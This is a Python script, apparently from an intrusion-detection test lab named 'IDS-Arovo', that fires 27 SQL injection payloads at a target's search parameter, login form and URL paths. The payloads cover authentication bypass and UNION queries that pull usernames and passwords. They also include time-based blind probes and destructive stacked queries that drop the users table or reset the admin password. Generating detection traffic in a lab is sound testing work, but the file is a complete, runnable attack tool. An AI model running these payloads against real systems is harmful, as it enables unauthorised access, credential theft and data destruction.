#!/usr/bin/env python3
"""
IDS-Arovo: SQL Injection Test Script
=====================================
Sends various SQL injection payloads to the target web application.
"""

import sys
import time
import urllib.parse
import http.client

TARGET = sys.argv[1] if len(sys.argv) > 1 else "192.168.56.10"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 80

BANNER = """
╔════════════════════════════════════════════╗
║  💉 IDS-Arovo: SQL Injection Test          ║
╠════════════════════════════════════════════╣
║  Target: {target}:{port}                ║
╚════════════════════════════════════════════╝
""".format(target=TARGET, port=PORT)

# SQL Injection payloads
PAYLOADS = [
    # Classic injections
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "admin' --",
    "' OR 1=1 --",
    "' OR 1=1#",
    "') OR ('1'='1",

    # UNION-based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT username,password FROM users--",
    "' UNION ALL SELECT 1,2,3--",
    "1' UNION SELECT ALL FROM information_schema.tables--",

    # Error-based
    "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
    "' AND extractvalue(1,concat(0x7e,(SELECT version())))--",

    # Blind SQL injection
    "' AND 1=1--",
    "' AND 1=2--",
    "' AND SLEEP(5)--",
    "' AND BENCHMARK(10000000,SHA1('test'))--",
    "'; WAITFOR DELAY '0:0:5'--",

    # Stacked queries
    "'; DROP TABLE users;--",
    "'; INSERT INTO users VALUES('hacker','hacked');--",
    "'; UPDATE users SET password='hacked' WHERE username='admin';--",

    # Time-based blind
    "' OR IF(1=1,SLEEP(3),0)--",
    "' OR (SELECT * FROM (SELECT(SLEEP(3)))a)--",

    # Auth bypass
    "admin'/*",
    "' OR ''='",
    "' OR 1=1 LIMIT 1--",
]

def send_request(method, path, params=None, body=None):
    """Send HTTP request to target."""
    try:
        conn = http.client.HTTPConnection(TARGET, PORT, timeout=10)
        
        if method == "GET":
            url = f"{path}?{urllib.parse.urlencode(params)}" if params else path
            conn.request("GET", url)
        elif method == "POST":
            headers = {"Content-Type": "application/x-www-form-urlencoded"}
            conn.request("POST", path, urllib.parse.urlencode(body), headers)
        
        response = conn.getresponse()
        status = response.status
        conn.close()
        return status
    except Exception as e:
        return str(e)

def main():
    print(BANNER)
    
    total = len(PAYLOADS) * 3  # 3 attack vectors per payload
    count = 0
    
    print(f"[*] Loaded {len(PAYLOADS)} SQL injection payloads")
    print(f"[*] Total requests: {total}")
    print()
    
    # Attack 1: GET parameter injection (search)
    print("[1/3] 💉 GET Parameter Injection (search)...")
    print("─" * 45)
    for i, payload in enumerate(PAYLOADS, 1):
        count += 1
        status = send_request("GET", "/search.php", {"q": payload})
        print(f"  [{count:3d}/{total}] GET /search.php?q={payload[:40]:<40} => {status}")
        time.sleep(0.3)
    print()
    
    # Attack 2: POST login form injection
    print("[2/3] 💉 POST Login Form Injection...")
    print("─" * 45)
    for i, payload in enumerate(PAYLOADS, 1):
        count += 1
        status = send_request("POST", "/login.php", body={
            "username": payload,
            "password": "anything"
        })
        print(f"  [{count:3d}/{total}] POST /login.php username={payload[:35]:<35} => {status}")
        time.sleep(0.3)
    print()
    
    # Attack 3: URL path injection
    print("[3/3] 💉 URL Path Injection...")
    print("─" * 45)
    for i, payload in enumerate(PAYLOADS, 1):
        count += 1
        encoded = urllib.parse.quote(payload)
        status = send_request("GET", f"/user/{encoded}")
        print(f"  [{count:3d}/{total}] GET /user/{payload[:40]:<40} => {status}")
        time.sleep(0.3)
    print()
    
    print("═" * 45)
    print(f"✅ SQL Injection test complete! ({total} requests sent)")
    print("═" * 45)

if __name__ == "__main__":
    main()
